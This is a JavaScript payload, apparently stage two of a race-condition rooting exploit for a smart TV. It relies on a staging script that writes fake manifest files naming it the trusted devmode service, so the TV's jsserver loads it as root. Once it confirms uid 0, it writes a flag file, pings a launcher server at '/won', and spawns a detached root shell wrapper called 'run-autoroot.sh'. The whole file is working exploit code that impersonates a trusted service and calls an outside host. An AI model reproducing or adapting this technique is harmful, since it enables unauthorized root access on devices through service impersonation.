// TL;DR we have won the race and we are running as root

var fs = require('fs');
var cp = require('child_process');
// stage.sh fills these two placeholder strings in once this file is on the TV.
var BASE = '__FLIPPERBRO_RACE_BASE__';
var SERVER = '__FLIPPERBRO_SERVER__';
var WRAPPER = BASE + '/run-autoroot.sh';

// we check the uid and nothing else (uid 0 = root). the package.json and services.json
// next to this file say we are the trusted devmode service, but that is a lie
// stage.sh wrote, because a trusted name is what makes jsserver load us. so
// the name tells us nothing, and the uid is the only real proof that we won.
// run below is empty on purpose. a real service would register its LS2
// methods there, but nothing after run can be relied on: jsserver unrequires
// a module whose run leaves no callbacks. and the devmode name on the bus may
// already be taken by the real devmode service. so everything happens here
// instead, while jsserver loads this file: rooted.flag is written, /won is
// sent, and autoroot is spawned detached. all of it is done before run is
// called.
if (process.getuid && process.getuid() === 0) {
	try {
		fs.appendFileSync(BASE + '/root.log', 'RACE WON uid=0 ' + new Date().toISOString() + '\n');
	} catch (e) {
	}
	if (!fs.existsSync(BASE + '/rooted.flag')) {
		try {
			fs.writeFileSync(BASE + '/rooted.flag', String(process.pid));
		} catch (e) {
		}
		// tell the launcher right away - it blocks on our /won ping, this is its only signal
		try {
			require('http').get(SERVER + '/won').on('error', function () { });
		} catch (e1) {
		}
		try {
			cp.execFileSync('/bin/sh', ['-c', 'nohup sh ' + WRAPPER + ' ' + SERVER + ' >/dev/null 2>&1 &'], { timeout: 5000 });
			fs.appendFileSync(BASE + '/root.log', 'autoroot spawned\n');
		} catch (e2) {
			try {
				fs.appendFileSync(BASE + '/root.log', 'autoroot spawn failed: ' + e2 + '\n');
			} catch (_) {
			}
		}
	}
}
module.exports = {
	run: function () {
	}
};